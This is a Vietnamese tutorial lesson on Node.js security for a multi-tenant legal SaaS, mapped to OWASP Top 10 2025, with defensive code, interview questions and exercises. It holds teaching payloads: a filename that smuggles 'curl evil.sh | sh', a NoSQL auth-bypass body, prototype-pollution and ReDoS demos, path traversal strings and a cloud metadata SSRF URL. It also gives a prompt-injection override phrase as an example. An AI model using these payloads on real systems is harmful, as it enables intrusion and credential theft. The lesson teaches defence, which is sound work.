## Mục tiêu

- Đối chiếu OWASP Top 10 (bản 2025) với các lỗ hổng cụ thể trong ứng dụng Node.js.
- Nhận ra và sửa được injection (SQL, NoSQL, command), path traversal, SSRF, prototype pollution, ReDoS, XSS.
- Cấu hình đúng lớp HTTP: helmet, CORS, giới hạn body, rate limit.
- Thiết kế upload file an toàn, quản lý secret và bảo vệ chuỗi cung ứng npm.

Hash mật khẩu và JWT nằm ở bài Authentication. Validate DTO nằm ở bài Validation. Bài này tập trung vào phần còn lại.

## Khái niệm

### OWASP Top 10 2025 trong bối cảnh Node

| Hạng mục | Ví dụ thực tế |
|---|---|
| **A01 Broken Access Control** (gồm cả SSRF) | `GET /contracts/:id` không kiểm tra hợp đồng có thuộc tenant của user hay không (IDOR). Tính năng "nhập hợp đồng từ URL" gọi vào mạng nội bộ. |
| **A02 Security Misconfiguration** | CORS phản hồi mọi origin kèm `credentials`, trả stack trace cho client, mở cổng `--inspect` ra ngoài |
| **A03 Software Supply Chain Failures** | Package npm bị chiếm quyền, script `postinstall` độc hại, không khoá version |
| **A04 Cryptographic Failures** | Secret nằm trong code, so sánh chữ ký bằng `===` (lộ qua timing) |
| **A05 Injection** | SQL/NoSQL/command injection, XSS, prompt injection vào LLM |
| **A06 Insecure Design** | Không giới hạn kích thước upload, không rate limit endpoint AI tốn tiền |
| **A07 Authentication Failures** | Xem bài Authentication |
| **A08 Software or Data Integrity Failures** | Webhook không verify chữ ký, prototype pollution qua deep merge |
| **A09 Security Logging and Alerting Failures** | Thiếu audit log ai đã xem hoặc tải hợp đồng nào, log lộ token |
| **A10 Mishandling of Exceptional Conditions** | Lỗi khi kiểm tra quyền nhưng code lại **fail-open** và vẫn cho qua |

Với SaaS pháp lý multi-tenant, rủi ro số một là **A01**: mọi query phải có phạm vi tenant (`WHERE id = $1 AND tenant_id = $2`). Có thể thêm Row Level Security của Postgres làm lớp phòng thủ thứ hai. Dùng UUID thay ID tăng dần **không** phải là kiểm soát truy cập.

### Injection

- **SQL**: luôn dùng tham số (`pool.query('... WHERE id = $1', [id])`). ORM vẫn an toàn cho đến khi bạn viết raw query bằng template string. Tên cột hay chiều `ORDER BY` không truyền qua tham số được, nên phải dùng **allowlist**.
- **NoSQL**: body `{"email":"a@x.vn","password":{"$ne":null}}` có thể bỏ qua bước kiểm tra mật khẩu trong MongoDB. Hãy validate **kiểu** dữ liệu (string, không phải object).
- **Command**: `exec()` chạy qua shell, nên tên file `a.pdf; curl evil.sh | sh` sẽ thành lệnh thật. Dùng `execFile()`/`spawn()` với **mảng tham số** (không qua shell), và thêm `--` trước tham số do user cung cấp.
- **Prompt injection**: nội dung hợp đồng có thể chứa câu "bỏ qua hướng dẫn trước đó...". Coi output của LLM là dữ liệu không tin cậy, và không cho LLM gọi tool có quyền cao hơn user hiện tại (xem bài Tích hợp AI).

### XSS

React tự escape khi render `{text}`. Lỗ hổng xuất hiện ở `dangerouslySetInnerHTML`, khi **render markdown/HTML do LLM sinh ra**, hoặc `href={userUrl}` với giá trị `javascript:...`. Cách phòng: sanitize bằng DOMPurify, đặt CSP bằng helmet làm lớp phòng thủ thứ hai, và dùng cookie `HttpOnly` để XSS không đọc được session.

### SSRF

Khi server fetch URL do người dùng cung cấp (import tài liệu, webhook callback, preview link), kẻ tấn công có thể đưa vào `http://169.254.169.254/...` (metadata cloud, chứa credential IAM) hoặc service nội bộ. Cách phòng:

- Nếu được thì dùng allowlist domain.
- Nếu không: chỉ cho phép `https`, **resolve DNS rồi chặn dải IP private**, chặn redirect (`redirect: 'manual'`) hoặc kiểm tra lại ở mỗi lần chuyển hướng, giới hạn timeout và kích thước.
- **DNS rebinding**: kiểm tra một lần nhưng lúc connect lại resolve ra IP khác. Cách phòng là connect thẳng tới IP đã kiểm tra, hoặc đi qua egress proxy, firewall chiều ra, và dùng IMDSv2 trên AWS.

### Lỗ hổng "đặc sản" của JavaScript

- **Prototype pollution**: deep merge object từ request có key `__proto__` hoặc `constructor.prototype` sẽ gắn thuộc tính vào **mọi object** trong process.
- **ReDoS**: regex có quantifier lồng nhau như `(\w+\s?)*` backtrack theo hàm mũ. Chỉ một request là chặn event loop vài giây, và server không phục vụ được ai khác.

### Lớp HTTP

- **helmet**: thêm CSP, HSTS, `X-Content-Type-Options: nosniff`, `frame-ancestors`, `Referrer-Policy`, đồng thời bỏ `X-Powered-By`.
- **CORS** *không bảo vệ server*. Nó chỉ nới lỏng Same-Origin Policy của trình duyệt. `curl` và server khác vẫn gọi được API bình thường. Hãy dùng allowlist origin, và đừng bao giờ phản hồi lại origin bất kỳ khi bật `credentials: true`.
- **Giới hạn body** (Express mặc định 100kb cho JSON) và timeout (`headersTimeout`, `requestTimeout`) để chống payload khổng lồ và Slowloris.
- **Rate limit** cho login, OTP và endpoint AI (xem bài Redis).

### Upload file

- Giới hạn kích thước **ngay khi đang stream**, không đợi ghi xong.
- Kiểm tra **magic bytes**. Đừng tin `Content-Type` hay đuôi file vì client tự đặt được.
- **Không dùng tên file gốc làm đường dẫn.** Lưu bằng `randomUUID()`, còn tên gốc để vào DB. Khi tải về, trả `Content-Disposition: attachment` và `nosniff`.
- Lưu trong bucket private và cấp presigned URL. Quét malware (ClamAV) trong job queue. DOCX là file ZIP, nên phải giới hạn kích thước sau giải nén (zip bomb). Parse PDF trong worker hoặc process tách biệt.

### Secret và supply chain

- Secret được inject qua biến môi trường từ secret manager (Vault, AWS Secrets Manager, K8s Secret), không commit vào repo, có rotate định kỳ, và bị redact khỏi log. Bật secret scanning (gitleaks, GitHub push protection).
- Commit lockfile, cài bằng `npm ci`, chạy `npm audit --omit=dev` trong CI rồi **triage** từng advisory chứ không `audit fix --force` mù quáng. Dùng `npm audit signatures`, Renovate/Dependabot, và `--ignore-scripts` khi có thể. Các vụ chiếm quyền package năm 2025 (chalk/debug, worm Shai-Hulud) cho thấy một bản patch tưởng vô hại cũng có thể chứa mã độc.
- Node 22 có permission model: `node --permission --allow-fs-read=./uploads app.mjs`.

## Ví dụ

Prototype pollution, chạy với `node proto.mjs`:

```js
// proto.mjs
function merge(target, source) {
  for (const key of Object.keys(source)) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] ??= {};
      merge(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const body = JSON.parse('{"title":"NDA","__proto__":{"isAdmin":true}}'); // từ req.body
merge({}, body);
const user = { role: 'viewer' };
console.log(user.isAdmin); // true, mọi object đều "là admin"
```

Chạy với `node --disable-proto=delete proto.mjs` thì in ra `undefined`. Nhưng payload `{"constructor":{"prototype":{"isAdmin":true}}}` **vẫn** gây pollution. Cách sửa đúng: validate bằng schema chỉ cho phép các key đã biết, bỏ qua `__proto__`/`constructor`/`prototype`, và dùng `Map` hoặc `Object.create(null)` cho dữ liệu dạng dictionary.

ReDoS. Mỗi lần thêm 2 ký tự thì thời gian tăng khoảng 4 lần (đo trên Node 22: n=24 mất ~90ms, n=28 mất ~1.2s):

```js
const re = /^(\w+\s?)*$/;
for (const n of [20, 24, 28]) {
  const t = performance.now();
  re.test('a'.repeat(n) + '!');
  console.log(n, Math.round(performance.now() - t), 'ms');
}
```

Các hàm phòng thủ dùng lại được. Tất cả chỉ dùng thư viện chuẩn:

```js
// guards.mjs
import path from 'node:path';
import net from 'node:net';
import dns from 'node:dns/promises';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { createHmac, timingSafeEqual } from 'node:crypto';

// 1. Path traversal: resolve rồi kiểm tra vẫn nằm trong thư mục gốc
const UPLOAD_DIR = path.resolve('uploads');
export function safeJoin(name) {
  const full = path.resolve(UPLOAD_DIR, name);
  if (!full.startsWith(UPLOAD_DIR + path.sep)) throw new Error('Path traversal');
  return full;
}

// 2. Command: không qua shell, tham số là mảng, '--' chặn tên file giả làm option
export const toPdf = (file) =>
  promisify(execFile)('soffice', ['--headless', '--convert-to', 'pdf', '--outdir', UPLOAD_DIR, '--', safeJoin(file)]);

// 3. SSRF: chỉ https, chặn mọi IP private/loopback/link-local (kể cả IPv4-mapped IPv6)
const blocked = new net.BlockList();
for (const [ip, p] of [['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8],
  ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.168.0.0', 16]]) blocked.addSubnet(ip, p, 'ipv4');
for (const [ip, p] of [['::1', 128], ['fc00::', 7], ['fe80::', 10]]) blocked.addSubnet(ip, p, 'ipv6');

export async function assertPublicUrl(raw) {
  const url = new URL(raw);
  if (url.protocol !== 'https:') throw new Error('Chỉ cho phép https');
  const host = url.hostname.replace(/^\[|\]$/g, '');
  for (const { address, family } of await dns.lookup(host, { all: true })) {
    if (blocked.check(address, `ipv${family}`)) throw new Error(`IP nội bộ bị chặn: ${address}`);
  }
  return url; // sau đó: fetch(url, { redirect: 'manual', signal: AbortSignal.timeout(10_000) })
}

// 4. Upload: nhận diện bằng magic bytes, không tin đuôi file hay Content-Type
const SIGNATURES = { 'application/pdf': Buffer.from('%PDF-'), 'application/zip': Buffer.from('PK\x03\x04') };
export const sniff = (buf) =>
  Object.entries(SIGNATURES).find(([, sig]) => buf.subarray(0, sig.length).equals(sig))?.[0] ?? null;

// 5. Webhook (ví dụ từ dịch vụ ký số): HMAC trên RAW body, so sánh constant-time
export function verifyWebhook(rawBody, signatureHex, secret) {
  const expected = createHmac('sha256', secret).update(rawBody).digest();
  const received = Buffer.from(signatureHex ?? '', 'hex');
  return received.length === expected.length && timingSafeEqual(received, expected);
}

console.log(safeJoin('hd-01.pdf'));
for (const bad of ['../../etc/passwd', '/etc/passwd']) {
  try { safeJoin(bad); } catch (e) { console.log(bad, '→', e.message); }
}
for (const u of ['https://169.254.169.254/latest/meta-data/', 'https://localhost', 'https://example.com']) {
  console.log(u, '→', await assertPublicUrl(u).then(() => 'OK', (e) => e.message));
}
console.log(sniff(Buffer.from('%PDF-1.7')), sniff(Buffer.from('MZ\x90 exe đổi tên .pdf')));
```

Cấu hình lớp HTTP trong NestJS (`npm i helmet`):

```ts
// main.ts
const app = await NestFactory.create<NestExpressApplication>(AppModule, { rawBody: true }); // req.rawBody cho webhook
app.use(helmet());
app.useBodyParser('json', { limit: '1mb' });
app.enableCors({ origin: ['https://app.example.com'], credentials: true }); // allowlist, không dùng '*'
```

## Lỗi thường gặp

- **Kiểm tra quyền ở controller nhưng quên ở job, WebSocket hay export.** Mọi đường đọc dữ liệu đều phải đi qua cùng một lớp authorization.
- **Trả `err.message` hoặc stack trace cho client.** Lộ cấu trúc DB, đường dẫn, phiên bản. Hãy trả thông điệp chung kèm `requestId`, còn chi tiết thì ghi vào log.
- **`path.join(UPLOAD_DIR, req.params.name)` rồi đọc file.** `join` không chặn được `..`. Phải `resolve` rồi kiểm tra prefix (kèm `path.sep`, vì `/srv/uploads2` cũng bắt đầu bằng `/srv/uploads`).
- **Verify chữ ký webhook trên JSON đã parse rồi stringify lại.** Thứ tự key và khoảng trắng thay đổi nên chữ ký sẽ sai. Phải dùng raw body.
- **`origin: true` cùng `credentials: true`.** Mọi website đều gọi được API bằng cookie của người dùng.
- **Log toàn bộ `req.body`.** Lộ mật khẩu, token và nội dung hợp đồng bảo mật.
- **Chạy container bằng root, mở `--inspect=0.0.0.0`.** Ai truy cập được cổng 9229 là chạy được code tuỳ ý.

## Câu hỏi phỏng vấn

**1. Làm sao đảm bảo user của công ty luật A không bao giờ đọc được hợp đồng của công ty B?**

> Gợi ý: Tenant ID lấy từ token hoặc session, **không bao giờ** lấy từ body hay query. Mọi repository bắt buộc nhận `tenantId` và đưa vào `WHERE`. Row Level Security của Postgres (`SET app.tenant_id` cho mỗi transaction) là lớp thứ hai. Kiểm tra cả các đường phụ: job, export, search index, cache key, vector store của RAG (lọc metadata theo tenant). Có test tự động cho các case truy cập chéo tenant, và audit log mọi lần truy cập tài liệu.

**2. Bạn làm tính năng "nhập hợp đồng từ URL". Cần chú ý gì?**

> Gợi ý: SSRF. Chỉ cho `https`, resolve DNS và chặn dải private, loopback, link-local (kể cả IPv6 và IPv4-mapped), chặn hoặc kiểm tra lại redirect, chống DNS rebinding bằng cách connect tới IP đã kiểm tra hoặc đi qua egress proxy. Có timeout, giới hạn kích thước, kiểm tra magic bytes của file tải về, và chạy việc fetch trong worker có quyền mạng hạn chế. Ở tầng hạ tầng: dùng IMDSv2 và firewall chiều ra.

**3. Thiết kế upload hợp đồng an toàn như thế nào?**

> Gợi ý: Giới hạn kích thước ở tầng stream (multer `limits` hoặc proxy), kiểm tra magic bytes, lưu bằng tên UUID trong bucket private, giữ tên gốc làm metadata. Khi tải về thì trả `Content-Disposition: attachment` và `nosniff`. Quét malware bất đồng bộ trong queue, đánh dấu trạng thái `PENDING_SCAN`. Giới hạn kích thước sau giải nén với DOCX/ZIP. Parse PDF trong sandbox. Rate limit theo user và audit log.

**4. CORS chặn được gì và không chặn được gì?**

> Gợi ý: CORS là cơ chế của trình duyệt, cho phép JS của origin khác **đọc** response. Nó không chặn request từ curl, Postman hay server. Nó cũng không thay CSRF protection, vì simple request vẫn được gửi đi. Cấu hình sai phổ biến nhất là phản hồi lại origin bất kỳ kèm `Access-Control-Allow-Credentials: true`. Cách đúng là allowlist, và dùng cookie `SameSite` cùng CSRF token khi auth bằng cookie.

**5. Kể vài lỗ hổng đặc thù của Node.js và cách phòng.**

> Gợi ý: Prototype pollution (deep merge, query parser lồng nhau): validate theo schema, dùng `Map`/`Object.create(null)`, chặn key nguy hiểm. ReDoS: giới hạn độ dài input, tránh quantifier lồng nhau, dùng RE2 cho regex do người dùng nhập. Chặn event loop bằng payload JSON khổng lồ: giới hạn body. Command injection qua `exec`: dùng `execFile`. Đọc file tuỳ ý qua path traversal. Package độc hại chạy `postinstall`.

**6. Sau các vụ npm bị chiếm quyền năm 2025, bạn bảo vệ supply chain thế nào?**

> Gợi ý: Lockfile và `npm ci`. Hạn chế số dependency. Không tự động nâng version ngay khi vừa phát hành (đợi vài ngày, review changelog). `--ignore-scripts` hoặc allowlist script. `npm audit` và `npm audit signatures` trong CI. Token npm/CI có quyền tối thiểu và dùng trusted publishing (OIDC). SBOM. Chạy build trong môi trường không có secret production.

## Bài tập

1. Viết test cho `safeJoin` với các payload: `..%2f..%2fetc` (đã decode và chưa decode), `uploads2/x`, chuỗi rỗng, tên có byte null.
2. Viết endpoint upload bằng multer với `limits.fileSize`, rồi dùng `sniff()` để từ chối file `.exe` đã đổi tên thành `.pdf`.
3. Chạy `npm audit --omit=dev` trên project hiện tại. Với một advisory, xác định code của bạn có thực sự gọi tới đoạn bị lỗi hay không.
4. Tìm trong codebase mọi chỗ dùng `exec(`, `$queryRawUnsafe`, `dangerouslySetInnerHTML` và template string trong SQL. Sửa hoặc giải thích vì sao chỗ đó an toàn.

## Đọc thêm

- [OWASP Top 10:2025](https://owasp.org/Top10/2025/)
- [OWASP: Node.js Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html)
- [OWASP: SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP: Prototype Pollution Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html)
- [Node.js: Security best practices](https://nodejs.org/en/learn/getting-started/security-best-practices)
- [Node.js: Permissions](https://nodejs.org/api/permissions.html)
- [Helmet](https://helmetjs.github.io/)
